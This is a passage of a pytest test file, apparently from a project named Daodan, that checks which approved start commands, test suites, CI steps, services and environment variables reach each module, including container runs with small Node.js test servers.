"""What step 7 runs against what the person approved: the commands shown ticked, the choices kept after a confirmation
or a replay, the suites planned together, the person's own build, the CI steps and variables each slot gets, who a
confirmation names, and, in Kiri, the commands and variables that reach each module. A test marked `xfail` asserts the
correct behaviour of a defect still open (its reason says which); once the defect is fixed it passes, the strict marker
fails the run, and the marker goes. A test whose name says `documents` pins today's behaviour where the correct one
waits for an owner's decision, named beside it.

The `real_kiri` tests run the project's code only in Daodan's Kiri:

    gh workflow run windows-containers.yml --ref develop -f 'tests=tests/test_findings_selection.py -k real_kiri'
"""
from __future__ import annotations

import json
import os
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import pytest

from daodan.core import commands, dynamic, egress
from daodan.core.dynamic import app, recipe
from daodan.core.dynamic import python as python_observer
from daodan.core.pipeline import plan as planning
from daodan.core.premap import mercury_ci
from daodan.core.preparation import system_packages

NEEDS_KIRI = pytest.mark.skipif(os.environ.get("DAODAN_MODULE_RUNTIME_SMOKE") != "1",
                                reason="set DAODAN_MODULE_RUNTIME_SMOKE=1 to run a real container")
NPM_START = {"root": "web", "mode": "start", "runner": "npm", "argv": ["npm", "run", "start"],
             "declared_in": "web/package.json#scripts.start", "port": 3000, "needs_build": False}
PYPROJECT = '[project]\nname = "p"\nversion = "1"\n[tool.pytest.ini_options]\ntestpaths = ["tests"]\n'


@pytest.fixture
def project(tmp_path):
    folder = tmp_path / "project"
    (folder / "web").mkdir(parents=True)
    (folder / "api").mkdir(parents=True)
    return str(folder.resolve())


def test_a_slot_shown_ticked_runs_on_a_replay(project):
    """A new Yes can include api. The saved plan for Retry must show that only web is approved."""
    record = commands.merged({"starts": [NPM_START]}, project)
    alternatives = dynamic.offered(None, record)
    commands.choose(project, dynamic.all_commands({dynamic.APP: alternatives}, []))
    commands.set(project, {"kind": "starts", "root": "api", "argv": ["python", "-m", "http.server", "8000"]}, "user")
    alternatives = dynamic.offered(None, commands.merged({"starts": [NPM_START]}, project))
    choices = commands.chosen(project)
    shown = planning._alternatives(alternatives, [], choices)
    none = planning._listed(shown, choices)["none_chosen"]
    ticked = set()
    for one in shown:
        slot = (one["kind"], one["root"])
        chosen_here = any(other["chosen"] for other in shown if (other["kind"], other["root"]) == slot)
        if one["chosen"] or (not chosen_here and one["preselected"] and
                             {"kind": one["kind"], "root": one["root"], "runner": None} not in none):
            ticked.add(one["root"])
    ran = {one["root"] for one in dynamic.picked(alternatives, choices)}
    assert {one["root"] for one in dynamic.all_commands({dynamic.APP: alternatives}, [])} == {"web", "api"}
    assert ticked == ran == {"web"}, {"shown": [(o["root"], o["source"], o["preselected"], o["chosen"]) for o in shown],
                           "ticked": sorted(ticked), "runs": sorted(ran)}


def test_a_chosen_proposal_still_runs_after_the_person_confirms_it(project):
    """The person ticks the assistant's start of `web`, then confirms the proposal (`commands.confirm`). Correct: the
    same command still runs, with no `chosen_command_gone`."""
    commands.set(project, {"kind": "starts", "root": "web", "argv": ["npm", "run", "serve"]}, "assistant")
    alternatives = dynamic.offered(None, commands.merged({"starts": [NPM_START]}, project))
    proposal = next(one for one in alternatives if one["source"] == "assistant")
    commands.choose(project, [proposal])
    before = [one["argv"] for one in dynamic.picked(alternatives, commands.chosen(project))]
    if before != [["npm", "run", "serve"]]:
        pytest.fail(f"setup: the chosen proposal is not what runs: {before}")
    commands.confirm(project, "starts", "web")
    alternatives = dynamic.offered(None, commands.merged({"starts": [NPM_START]}, project))
    choices = commands.chosen(project)
    after = [one["argv"] for one in dynamic.picked(alternatives, choices)]
    gone = [choice for choice in choices if not any(dynamic._same(choice, one) for one in alternatives)]
    assert after == [["npm", "run", "serve"]] and not gone, {
        "alternatives": [(o["source"], o.get("grade"), o["argv"]) for o in alternatives],
        "choices": choices, "runs": after, "gone": gone}


@pytest.mark.parametrize("tests", [
    pytest.param([{"root": ".", "runner": "tox", "argv": ["tox"], "source": "ci",
                   "declared_in": ".github/workflows/ci.yml#jobs.t.steps.1"},
                  {"root": ".", "runner": "pytest", "argv": ["pytest"], "declared_in": "pyproject.toml#tool.pytest"}],
                 id="tox-and-pytest"),
    pytest.param([{"root": ".", "runner": "pytest", "argv": ["pytest"], "declared_in": "pyproject.toml#tool.pytest"},
                  {"root": "tests/fixture", "runner": "pytest", "argv": ["pytest"], "source": "ci",
                   "declared_in": ".github/workflows/ci.yml#jobs.fixture.steps.1"}],
                 id="nested-pytest"),
])
def test_each_preselected_suite_runs_or_has_a_receipt(tests):
    """Two suites offered in two slots, both preselected (`dynamic.offered` plans one source at a time); the run plans
    them together (`_planned` and the observer's `plan`), whose plan can absorb one. Correct: every pick runs, or the
    combined plan or the run's `not_planned` receipt (`dynamic.unplanned`) says why it does not (F6, R3-21)."""
    texts = {"pyproject.toml": PYPROJECT, "tox.ini": "[tox]\nenv_list = py\n[testenv]\ncommands = pytest\n",
             "tests/fixture/pyproject.toml": PYPROJECT}
    record = {"units": [{"kind": "python-project", "root": "."}], "tests": tests, "toolchains": []}
    names = sorted(texts)

    def read(rel):
        return texts.get(rel, "")
    alternatives = dynamic.offered(SimpleNamespace(plan=python_observer.plan), record, names, read)
    picks = dynamic.picked(alternatives, None)
    if len(picks) != 2:
        pytest.fail(f"setup: not two preselected suites: {[(o['root'], o['runner']) for o in alternatives]}")
    planned = python_observer.plan(dynamic._planned(record, alternatives, picks), names, read)
    chosen = {(dynamic.slot(one), one["declared_in"]) for one in picks}
    selected = {(dynamic.slot(run), run.get("declared_in")) for run in planned["runs"]
                if (dynamic.slot(run), run.get("declared_in")) in chosen}
    said = {gap.get("path") for gap in [*planned["gaps"], *dynamic.unplanned(picks, planned)]}
    missing = [(one["root"], one["runner"]) for one in picks
               if (dynamic.slot(one), one["declared_in"]) not in selected and one["declared_in"] not in said]
    assert not missing, {"missing": missing, "runs": [(r["root"], r["runner"]) for r in planned["runs"]],
                         "gaps": planned["gaps"]}


def test_a_nested_pytest_suite_of_the_same_source_is_offered_or_told():
    """The project's files declare two pytest suites, the root's and one in `tests/fixture` (its own pyproject), both
    of source `project`. Correct: the inner suite is offered, or a gap says it is left to the root's run."""
    texts = {"pyproject.toml": PYPROJECT, "tests/fixture/pyproject.toml": PYPROJECT}
    record = {"units": [{"kind": "python-project", "root": "."}, {"kind": "python-project", "root": "tests/fixture"}],
              "toolchains": [], "tests": [
                  {"root": ".", "runner": "pytest", "argv": ["pytest"], "declared_in": "pyproject.toml#tool.pytest"},
                  {"root": "tests/fixture", "runner": "pytest", "argv": ["pytest"],
                   "declared_in": "tests/fixture/pyproject.toml#tool.pytest"}]}
    names = sorted(texts)
    alternatives = dynamic.offered(SimpleNamespace(plan=python_observer.plan), record, names,
                                   lambda rel: texts.get(rel, ""))
    planned = python_observer.plan(record, names, lambda rel: texts.get(rel, ""))
    told = [gap for gap in planned["gaps"] if "tests/fixture" in json.dumps(gap)]
    assert "tests/fixture" in {one["root"] for one in alternatives} or told, {
        "alternatives": [(o["root"], o["runner"], o["source"]) for o in alternatives], "gaps": planned["gaps"]}


def test_an_empty_selection_blocks_declared_and_rediscovered_tests(tmp_path):
    from daodan.core.dynamic import module_runtime

    record = {"tests": [dict(PYTEST, argv=["pytest"])]}
    (tmp_path / "pyproject.toml").write_text(PYPROJECT, encoding="utf-8")
    one = {"root": ".", "family": "python"}
    assert module_runtime.tests(record, one, tmp_path)
    for choices in ([], [{"kind": "starts", "root": ".", "source": "project"}],
                    [{"kind": "tests", "root": ".", "runner": "pytest", "source": None}]):
        assert module_runtime.tests(record, one, tmp_path, choices) == []


def test_suites_with_the_same_runner_keep_separate_approvals():
    from daodan.core.dynamic import module_runtime

    rows = [{"root": "pkg", "declared_in": f"pkg/package.json#scripts.{name}",
             "runner": "jest", "argv": ["npm", "run", name]} for name in ("unit", "integration")]
    chosen = dict(rows[1], kind="tests", source="project")
    checks = module_runtime.tests({"tests": rows}, {"root": "pkg"}, choices=[chosen])
    assert [row["argv"] for row in checks] == [chosen["argv"]]


@pytest.mark.parametrize("runner,variants", [
    ("cargo test", [["cargo", "test", "--all-features"], ["cargo", "test", "--no-default-features"]]),
    ("vitest", [["npm", "run", "unit"], ["npm", "run", "integration"]]),
])
def test_before_start_only_the_selected_matrix_arguments_run(runner, variants):
    from daodan.core.dynamic import module_runtime

    tests = [{"root": "shop", "runner": runner, "source": "ci", "declared_in": "ci.yml#jobs.test.steps.2",
              "argv": words} for words in variants]
    choice = dict(tests[1], kind="tests")
    checks = module_runtime.tests({"tests": tests}, {"root": "shop"}, choices=[choice])
    assert [row["argv"] for row in checks] == [variants[1]]


def test_a_python_selection_still_checks_the_original_declaration_before_start():
    from daodan.core.dynamic import module_runtime

    test = {**PYTEST, "source": "ci", "declared_in": "ci.yml#jobs.test.steps.2",
            "argv": ["uv", "run", "pytest", "-q"]}
    record = {"tests": [test]}
    [choice] = dynamic.preselected(dynamic.offered(python_observer, record, ["pyproject.toml"], lambda rel: ""))
    assert choice["argv"] != test["argv"]
    checks = module_runtime.tests(record, {"root": "."}, choices=[choice])
    assert [row["argv"] for row in checks] == [test["argv"]]

    record["tests"].append({**test, "argv": ["poetry", "run", "pytest", "-q"]})
    [ambiguous] = module_runtime.tests(record, {"root": "."}, choices=[choice])
    assert ambiguous["path"] == test["declared_in"] and ambiguous["argv"] is None
    assert not module_runtime.tests(record, {"root": "other"}, choices=[choice])


@pytest.mark.parametrize("source", ["ci", "assistant"])
def test_who_selected_a_suite_cannot_change_which_source_is_authorized(source):
    from daodan.core.dynamic import module_runtime

    suite = {"root": "pkg", "runner": "pytest", "declared_in": "ci.yml:3", "argv": ["pytest", "-q"]}
    declared = {**suite, "source": source}
    if source == "assistant":
        declared.update(by=source, grade=commands.GRADES[source])
    choice = {**suite, "kind": "tests", "source": source, "by": "flag"}
    checks = module_runtime.tests({"tests": [declared]}, {"root": "pkg"}, choices=[choice])
    assert [row["argv"] for row in checks] == [suite["argv"]]
    assert not module_runtime.tests({"tests": [suite]}, {"root": "pkg"}, choices=[choice])
    assert not module_runtime.tests({"tests": [declared]}, {"root": "pkg"}, choices=[{**choice, "argv": ["pytest"]}])


def test_the_person_s_build_runs_before_the_person_s_start(project):
    """In `web` the person states the start `npm run serve` and the build `npm run compile`. Correct: the planned app
    carries that build."""
    commands.set(project, {"kind": "starts", "root": "web", "argv": ["npm", "run", "serve"]}, "user")
    commands.set(project, {"kind": "builds", "root": "web", "argv": ["npm", "run", "compile"]}, "user")
    planned = app.plan(commands.merged({}, project))
    [web] = planned["apps"]
    assert (web.get("build") or {}).get("argv") == ["npm", "run", "compile"], {
        "apps": [(a["root"], a["argv"], a.get("build")) for a in planned["apps"]], "gaps": planned["gaps"]}


# ------------------------------------------------------------------------- what reaches each module, in Kiri

SIGNAL = "FINDINGS-SELECTION-CHECK-RAN"
PAGE = "<!doctype html><title>{title}</title><button onclick=\\\"document.title='pressed'\\\">{label}</button>"
WORKFLOW = ".github/workflows/ci.yml"


def server(port: int, title: str, tag: str) -> str:
    return ("const http = require('http');\n"
            f"console.log('{tag}-START MODE=' + process.env.MODE);\n"
            "http.createServer((req, res) => {\n"
            "  res.setHeader('content-type', 'text/html');\n"
            f"  res.end(\"{PAGE.format(title=title, label='Press')}\");\n"
            f"}}).listen({port}, '127.0.0.1', () => console.log('listening on http://localhost:{port}/'));\n")


def package(name: str, test: str | None = None) -> str:
    return json.dumps({"name": name, "private": True,
                       "scripts": {"start": f"node {name[0]}.js", **({"test": test} if test else {})}})


FILES = {
    # an HTTP start in web/ and a test command of the person's that no observer takes
    "web/package.json": package("web"),
    "web/w.js": server(3124, "web", "WEB"),
    "web/scripts/check.sh": ("#!/bin/sh\n"
                             f"echo \"{SIGNAL} cwd=$(pwd)\"\n"
                             f"echo \"{SIGNAL}\" > /daodan/out/findings-selection-signal 2>/dev/null || true\n"
                             "exit 1\n"),
    # the other start chosen, in api/
    "api/x": "api-ok\n",
    # two starts whose tests have CI steps with different variables
    "ua/package.json": package("ua", "node -e \"console.log('UA-TEST MODE=' + process.env.MODE)\""),
    "ua/u.js": server(3125, "ua", "UA"),
    "ub/package.json": package("ub", "node -e \"console.log('UB-TEST MODE=' + process.env.MODE)\""),
    "ub/u.js": server(3126, "ub", "UB"),
}


def npm(root: str) -> dict:
    return {"root": root, "mode": "start", "runner": "npm", "argv": ["npm", "run", "start"],
            "declared_in": f"{root}/package.json#scripts.start", "port": None, "needs_build": False}


def ci(root: str, job: str) -> list[dict]:
    """The `ci_steps` facts `premap/mercury_ci._ci_steps` writes for a job: step 1 before the tests, step 2 the tests."""
    tests = f"{root}/package.json#scripts.test"
    return [{"declared_in": f"{WORKFLOW}#jobs.{job}.steps.1", "cwd": root,
             "run": f"echo {root.upper()}-PRE-STEP-RAN MODE=$MODE", "tests": tests},
            {"declared_in": f"{WORKFLOW}#jobs.{job}.steps.2", "tests": tests, "test": True,
             "env": {"MODE": f"{root}-ci"}}]


@pytest.fixture(scope="module")
def run(tmp_path_factory):
    """Step 7's selection as `dynamic.run` makes it, with no observer planned (so the step says `runner_not_observed`
    for the person's test command): the App's «Yes» (`all_commands`, every eligible slot), the choices as
    `commands.chosen` reads them back, `picked` for both suites and starts, then `app.plan(...,
    verify=True)` and `app.observe` in Kiri, as `app.explore` calls them."""
    base = tmp_path_factory.mktemp("selection")
    project = base / "proj"
    for rel, text in FILES.items():
        (project / rel).parent.mkdir(parents=True, exist_ok=True)
        (project / rel).write_text(text, encoding="utf-8", newline="\n")
    (project / "web/scripts/check.sh").chmod(0o755)
    premap = {
        "units": [{"root": root, "kind": "npm-package", "name": root} for root in ("web", "ua", "ub")],
        "starts": [npm("web"), npm("ua"), npm("ub"),
                   {"root": "api", "mode": "start", "runner": "python", "declared_in": "api/x", "port": 8000,
                    "argv": ["python3", "-m", "http.server", "8000", "--bind", "127.0.0.1"], "needs_build": False}],
        "tests": [{"root": root, "runner": "npm", "declared_in": f"{root}/package.json#scripts.test", "args": []}
                  for root in ("ua", "ub")],
        "ci_steps": [*ci("ua", "ua"), *ci("ub", "ub")],
    }
    # the person's own row in the project file, in its real shape (`commands.entry`, `commands.merged`)
    with mock.patch("daodan.core.egress.person", return_value="findings"):
        row = commands.entry(str(project), {"kind": "tests", "root": "web", "argv": ["./scripts/check.sh"]}, "user")
    with mock.patch.object(commands, "listed", return_value=[commands._graded(row, None)]):
        record = commands.merged(premap, str(project))
    found = {dynamic.APP: dynamic.offered(None, record), dynamic.STAGES: dynamic.stage_alternatives(record)}
    every = [one for alternatives in found.values() for one in alternatives]
    choices = [commands._choice(str(project), one) for one in dynamic.all_commands(found, [])]
    not_observed = [test for test in dynamic.arbitrary(record)  # the condition of `runner_not_observed`
                    if test.get("grade") != commands.GRADES["assistant"] and not any(
                        dynamic.slot(one) == dynamic.slot(test) and one["declared_in"] == test.get("declared_in")
                        for one in every)]
    starts = dynamic.picked(found[dynamic.APP], choices)
    suites = [one for name, group in found.items() if name not in (dynamic.APP, dynamic.STAGES) for one in group]
    planned = app.plan(record, explore=True, verify=True, picked=starts, choices=choices, project=project,
                       checks=dynamic.picked(suites, choices))
    out = base / "runs"
    with egress.analysis(str(project), allow_all_hosts=True):
        seen = app.observe(project, planned, out)
    logs = {str(path.relative_to(out)): path.read_text(encoding="utf-8", errors="replace")[-3000:]
            for path in sorted(out.rglob("*")) if path.is_file()
            and (path.suffix == ".log" or path.name == "findings-selection-signal")}
    return {"choices": choices, "not_observed": not_observed, "planned": planned, "seen": seen, "logs": logs,
            "numbers": {one["root"]: index for index, one in enumerate(planned["apps"])}}


def row(run, root: str) -> dict:
    if run["seen"]["state"] != "ran":
        pytest.fail(f"setup: the run did not run: {run['seen']}")
    [one] = [one for one in run["seen"]["apps"] if one["root"] == root]
    return one


def startup_logs(run, root: str) -> dict:
    number = run["numbers"][root]
    module = None
    if run["planned"]["beside"].get("per_app"):
        module, number = f"module-{number}", 0
    names = {f"app-{number}.log", f"driver-{number}.log"}
    return {key: text for key, text in run["logs"].items() if Path(key).name in names
            and (module is None or module in Path(key).parts)}


@NEEDS_KIRI
def test_real_kiri_a_command_said_not_to_run_is_neither_chosen_nor_run(run):
    """An HTTP start in `web/` and `./scripts/check.sh` (the person's row, which no observer takes), a second start in
    `api/`, and the App's «Yes». Correct: the script is not among the choices and does not run (no signal in the logs,
    no `verify` with it), and the start of `web` starts."""
    if not any(test["argv"] == ["./scripts/check.sh"] for test in run["not_observed"]):
        pytest.fail(f"setup: the script is not a `runner_not_observed` command: {run['not_observed']}")
    [web] = [one for one in run["planned"]["apps"] if one["root"] == "web"]
    ran = {key: text for key, text in run["logs"].items() if SIGNAL in text}
    state = {"choices": run["choices"], "verify": web.get("verify"), "ran": ran}
    assert not any(choice.get("argv") == ["./scripts/check.sh"] for choice in run["choices"]), state
    assert not ran and not any(test.get("argv") == ["./scripts/check.sh"] for test in web.get("verify", ())), state


@NEEDS_KIRI
def test_real_kiri_the_start_the_person_chose_starts(run):
    """Same run. Correct: the start chosen in `web/` is `ready`, with no `app_not_started` for a test nobody chose."""
    web = row(run, "web")
    gaps = [gap for gap in run["seen"]["gaps"] if gap.get("path") in ("web/package.json#scripts.start", commands.FILE)]
    assert web["state"] == "ready" and not any(gap["kind"] == "app_not_started" for gap in gaps), (web, gaps)


@NEEDS_KIRI
def test_real_kiri_the_other_chosen_start_runs(run):
    """Control: the other start chosen, in `api/`, is `ready`."""
    api = row(run, "api")
    assert api["state"] == "ready", api


@NEEDS_KIRI
def test_real_kiri_a_start_does_not_receive_the_ci_variables_of_another_module(run):
    """`ua/` and `ub/` with the CI steps of their tests at `MODE=ua-ci` and `MODE=ub-ci`; no test chosen. Correct: the
    start of `ua` does not get the `MODE` of `ub`'s job (its own at most, or none)."""
    logs = startup_logs(run, "ua")
    started = [line for text in logs.values() for line in text.splitlines() if "UA-START MODE=" in line]
    if not started:
        pytest.fail(f"setup: the start of ua printed no MODE: {logs}")
    assert not any("MODE=ub-ci" in line for line in started), (started, run["planned"]["beside"])


@NEEDS_KIRI
def test_real_kiri_tests_that_were_never_offered_do_not_run(run):
    """Same run: the `npm test` of `ua/` and `ub/` were never offered (no observer planned) nor chosen. Correct: they do
    not run in the verification."""
    verify = {one["root"]: one.get("verify") for one in run["planned"]["apps"] if one["root"] in ("ua", "ub")}
    ran = {key: text[-400:] for key, text in run["logs"].items() if "-TEST MODE=" in text}
    assert not any(verify.values()) and not ran, (verify, ran)


# ------------------------------------------------------------------- CI steps and variables of each slot

PYTEST = {"runner": "pytest", "root": ".", "declared_in": "pyproject.toml"}


def ci_record(doc: dict, tests=()) -> dict:
    """The CI reader's facts for `doc` (jobs and steps as `workflow_linux.mjs` annotates them), with `tests`."""
    answer = {"returncode": 0, "stdout": f"{WORKFLOW}\n{json.dumps(doc)}\n", "stderr": ""}
    facts, gaps = mercury_ci._workflows(answer, lambda _: None, list(tests))
    return {"tests": list(tests), **facts, "gaps": gaps}


def ubuntu_job(*steps, **more) -> dict:
    return {"runs-on": "ubuntu-latest", "daodanUbuntu": True, **more,
            "steps": [{"daodanUbuntu": True, **(step if isinstance(step, dict) else {"run": step})} for step in steps]}


def test_a_saved_step_choice_that_no_longer_matches_is_told():
    """The person chose steps 0 and 2; the workflow then gained a step, so step 2 is the test step and the chosen
    install is step 1. Correct: a gap says the chosen step 2 is no longer a step before the tests."""
    suite, site = "pyproject.toml#tool.pytest", WORKFLOW + "#jobs.check.steps."
    test = {"runner": "pytest", "root": ".", "declared_in": suite}
    record = {"tests": [test], "ci_steps": [
        {"declared_in": site + "0", "tests": suite, "cwd": ".", "run": "./seed.sh"},
        {"declared_in": site + "1", "tests": suite, "cwd": ".", "run": "pip install -r requirements.txt"},
        {"declared_in": site + "2", "tests": suite, "test": True}]}
    choice = {"kind": "tests", "root": ".", "runner": "pytest", "source": "project", "declared_in": suite,
              "argv": None, "ci_steps": [site + "0", site + "2"]}
    resolved, gaps = dynamic._test_context(record, None, test, [choice], {}, {})
    assert [gap for gap in gaps if site + "2" in json.dumps(gap)], {"steps": resolved["steps"], "gaps": gaps}


def test_a_saved_ci_choice_does_not_run_another_command_at_the_same_place():
    """The person chose `pytest tests/unit` at `steps.3`; the workflow now runs `pytest tests/integration -m slow`
    there. Correct: the choice does not pick the new command."""
    place = WORKFLOW + "#jobs.test.steps.3"
    choice = {"kind": "tests", "root": ".", "runner": "pytest", "source": "ci", "declared_in": place,
              "argv": ["pytest", "tests/unit"]}
    moved = {**choice, "argv": ["pytest", "tests/integration", "-m", "slow"]}
    assert dynamic.picked([moved], [choice]) == []


def test_the_steps_shown_chosen_are_the_steps_that_run():
    """A jest suite with `npm ci` before it in CI, run by the observer as `{root: ".", runner: "node"}`. Correct: the
    steps the App shows chosen are those the default run runs."""
    suite = "jest.config.js"
    record = {"tests": [{"runner": "jest", "root": ".", "declared_in": suite}],
              "ci_steps": [{"declared_in": "ci.yml#jobs.t.steps.1", "tests": suite, "cwd": ".", "run": "npm ci"}]}
    bundle = dynamic.variables_of(record, None, "tests", ".", "node")
    shown = [step["declared_in"] for step in bundle["ci_steps"] if step["chosen"]]
    resolved, _ = dynamic._test_context(record, None, {"root": ".", "runner": "node"}, None, {}, {})
    assert [step["declared_in"] for step in resolved["steps"]] == shown == []
    exact = {"root": ".", "runner": "node", "declared_in": suite}
    bundle = dynamic.variables_of(record, None, "tests", ".", "node", declared_in=suite)
    resolved, _ = dynamic._test_context(record, None, exact, None, {}, {})
    assert [step["declared_in"] for step in resolved["steps"]] == [
        step["declared_in"] for step in bundle["ci_steps"] if step["chosen"]] == ["ci.yml#jobs.t.steps.1"]


def test_an_unlinked_install_of_the_root_is_offered_to_a_module_below_it():
    """`apt-get install libgtk-3-dev` in a root job with no test step, and a start in `apps/desktop`. Correct: the
    start is offered the install, not preselected."""
    record = {"ci_steps": [system_packages.option(".", ["apt-get", "install", "libgtk-3-dev"],
                                                  "ci.yml#jobs.t.steps.1")]}
    offered = dynamic.variables_of(record, None, "starts", "apps/desktop")["ci_steps"]
    assert [(step["packages"], step["preselected"]) for step in offered] == [(["libgtk-3-dev"], False)], offered
    app = {"root": "apps/desktop"}
    assert not recipe.Needs(record).together([app])["steps"]
    choice = {"kind": "starts", **app, "ci_steps": [offered[0]["declared_in"]]}
    [installed] = recipe.Needs(record, choices=[choice]).together([app])["steps"]
    assert installed["packages"] == ["libgtk-3-dev"] and installed["cwd"] == "."
    [original] = record["ci_steps"]
    for other in ({"tests": "root-suite"}, {"proposed_by": "assistant"}, {"cwd": "apps/client"},
                  {"project": True}, {"unresolved": True}):
        record["ci_steps"] = [{**original, **other}]
        assert not recipe.Needs(record, choices=[choice]).together([app])["steps"]


def test_the_preselected_ci_run_is_what_runs_beside_two_proposals():
    """`go test ./...` from CI, and two proposals of the assistant for the same slot. Correct: the planned runs are the
    picked one alone."""
    from daodan.core.dynamic import go
    grade = {"by": "assistant", "grade": "proposto", "proposed_by": "daodan.box.commands"}
    ci = WORKFLOW + "#jobs.test.steps.2"
    record = {"units": [{"kind": "go-module", "root": "."}], "tests": [
        {"root": ".", "runner": "go test", "argv": ["go", "test", "./..."], "source": "ci", "declared_in": ci},
        {"root": ".", "runner": "go test", "argv": ["go", "test", "-race", "./..."],
         "declared_in": "commands-box.json#commands.0", **grade},
        {"root": ".", "runner": "go test", "argv": ["go", "test", "-count=1", "./..."],
         "declared_in": "commands-box.json#commands.1", **grade}]}
    files, read = ["go.mod", "main.go", "main_test.go"], lambda rel: ""
    alternatives = dynamic.offered(go, record, files, read)
    picks = dynamic.picked(alternatives, None)
    if [one["declared_in"] for one in picks] != [ci]:
        pytest.fail(f"setup: the CI command is not the one preselected: {picks}")
    planned = go.plan(dynamic._planned(record, alternatives, picks), files, read)
    assert [run["declared_in"] for run in planned["runs"]] == [ci], planned["runs"]


def test_a_start_does_not_take_the_variables_of_the_ci_test_step_by_default():
    """`pytest` with `env: {RAILS_ENV: test}` in CI, and a start in the same folder. Correct: the start gets no
    variable by default."""
    record = ci_record({"jobs": {"check": ubuntu_job({"run": "pytest", "env": {"RAILS_ENV": "test"}})}}, [PYTEST])
    bundle = dynamic.variables_of(record, None, "starts", ".")
    assert dynamic.resolve_env(bundle, record)["env"] == {}
    assert recipe.Needs(record).together([{"root": "."}])["env"] == {}


def test_unbound_job_settings_are_private_options_only_for_a_suite_in_its_folder():
    doc = {"env": {"MODE": "common"}, "jobs": {"check": ubuntu_job(
        {"run": "./tools/check", "working-directory": "cart"},
        {"run": "./other", "working-directory": "excluded", "daodanUbuntu": False},
        env={"MODE": "test-mode-literal", "WORKERS": 2, "FROM_CI": "${{ secrets.VALUE }}",
             "bad name": "unusable"})}}
    record = ci_record(doc)
    source = "ci-job:" + WORKFLOW + "#jobs.check"
    chosen = {"kind": "tests", "root": "cart", "runner": "tool", "source": "project",
              "declared_in": "steps.md:1", "argv": ["tool", "test"], "env": {"MODE": source}}
    for kind, root in (("starts", "cart"), ("tests", "."), ("tests", "excluded")):
        assert not dynamic.variables_of(record, None, kind, root)["items"]
    for choice in (None, {"env_profile": "ci"}):
        bundle = dynamic.variables_of(record, None, "tests", "cart", "tool", choice=choice)
        assert {item["name"] for item in bundle["items"]} == {"MODE", "WORKERS"}
        assert all(item["options"][0]["kind"] == "ci-job" and item["options"][0]["hidden"]
                   for item in bundle["items"])
        assert all(item["chosen"] is item["preselected"] is None for item in bundle["items"])
        assert "test-mode-literal" not in json.dumps(bundle) and not bundle["profiles"]
        assert not dynamic.resolve_env(bundle, record)["secret_env"]
    assert dynamic.private_choice(chosen)
    context, _ = dynamic._test_context(record, None, chosen, [chosen], {}, [])
    assert context["secret_env"] == {"MODE": "test-mode-literal"} and not context["env"]
    replaced, _ = dynamic._test_context(record, None, {**chosen, "argv": ["tool", "other"]}, [chosen], {}, [])
    assert not replaced["secret_env"]


def test_a_job_without_a_bound_suite_cannot_change_defaults_or_grant_steps():
    doc = {"jobs": {
        "normal": ubuntu_job({"run": "pytest", "env": {"MODE": "linked"}}),
        "extra": ubuntu_job("./scripts/test", env={"MODE": "alternate", "X": "explicit"}),
        "foreign": ubuntu_job("./run", env={"UNAVAILABLE": "mac"}, daodanUbuntu=False),
        "unknown": ubuntu_job("./run", env={"UNRESOLVED": "maybe"}, daodanUbuntu=None)}}
    record = ci_record(doc, [PYTEST])
    for choice in (None, {"env_profile": "ci"}):
        bundle = dynamic.variables_of(record, None, "tests", ".", "pytest", choice=choice,
                                      declared_in=PYTEST["declared_in"])
        items = {item["name"]: item for item in bundle["items"]}
        assert set(items) == {"MODE", "X"} and len(items["MODE"]["options"]) == 2
        resolved = dynamic.resolve_env(bundle, record)
        assert resolved["env"] == {"MODE": "linked"}
        assert not resolved["steps"] and not resolved["secret_env"]
    stale = {"env": {"MODE": "ci-job:" + WORKFLOW + "#jobs.removed"}}
    bundle = dynamic.variables_of(record, None, "tests", ".", "pytest", choice=stale,
                                  declared_in=PYTEST["declared_in"])
    assert not dynamic.resolve_env(bundle, record)["env"]


def test_the_variables_of_a_job_without_a_suite_are_not_preselected_for_another_folder():
    """Job `e2e` runs `./run-e2e.sh` with `X=1` and a postgres service; a start in `some/other/folder`. Correct: `X`
    is offered as another folder's and not given."""
    doc = {"jobs": {"e2e": ubuntu_job("./run-e2e.sh", env={"X": "1"}, services={"db": {"image": "postgres:16"}})}}
    record = ci_record(doc)
    bundle = dynamic.variables_of(record, None, "starts", "some/other/folder")
    assert dynamic.resolve_env(bundle, record)["env"] == {}, bundle["items"]


def test_ci_services_follow_the_job_of_the_module_being_started():
    """The API and worker use different PostgreSQL versions. An unrelated web start needs neither."""
    api = {"runner": "pytest", "root": "api", "declared_in": "api/pyproject.toml"}
    worker = {"runner": "pytest", "root": "worker", "declared_in": "worker/pytest.ini"}
    doc = {"jobs": {"api": ubuntu_job({"run": "pytest", "working-directory": "api"},
                                      services={"postgres": {"image": "postgres:16"}}),
                    "worker": ubuntu_job({"run": "pytest", "working-directory": "worker"},
                                         services={"redis": {"image": "redis:7"}, "postgres": {"image": "postgres:13"}})}}
    record = ci_record(doc, [api, worker])
    web = recipe.Needs(record).together([{"root": "web"}])
    assert not web["services"] and not web["paths"] and not web["gaps"]
    pair = recipe.Needs(record).together([{"root": "api"}, {"root": "worker"}])
    first, second = pair["per_app"]
    assert [s["image"] for s in first["services"]] == ["postgres:16"]
    assert {s["image"] for s in second["services"]} == {"postgres:13", "redis:7"}
    assert not any(g["kind"] == "service_unavailable" for g in pair["gaps"])
    assert "jobs.worker" in second["paths"]["postgres"]
    plans = dynamic.service_plans(record, ["api", "worker", "web"])
    assert plans["api"]["services"] == first["services"]
    assert plans["worker"]["services"] == second["services"]
    assert not plans["web"]["services"]


def test_a_compose_step_supplies_only_its_suite_and_the_default_job_keeps_no_other_values():
    path = WORKFLOW + "#jobs.build.steps."
    record = {"tests": [{"root": "lib", "declared_in": "lib/pytest.ini"}],
              "services": [{"declared_in": path + "1.services.api", "name": "api", "image": "example:1",
                            "job_env": {"API_PORT": "5500"}}],
              "ci_steps": [{"declared_in": path + "2", "tests": "lib/pytest.ini", "test": True}]}
    for root in ("lib", ".", "web"):
        resolved = recipe.Needs(record, choices=[]).together([{"root": root}])
        assert bool(resolved["services"]) == (root == "lib")
        assert resolved["env"] == ({"API_PORT": "5500"} if root == "lib" else {})


def test_an_unbound_job_does_not_make_the_frontend_depend_on_its_database():
    record = ci_record({"jobs": {"db": ubuntu_job("./db-test", services={"db": {"image": "postgres:16"}},
                                                 env={"SCHEMA": "database"})}})
    web = recipe.Needs(record).together([{"root": "client"}])
    assert not web["services"] and not web["env"]
    assert [s["name"] for s in recipe.Needs(record).together([{"root": "."}])["services"]] == ["db"]


def test_ci_test_ports_belong_to_their_suites_and_do_not_leak_into_starts():
    record = {"tests": [{"root": "api", "runner": "pytest", "declared_in": "api/pyproject.toml"},
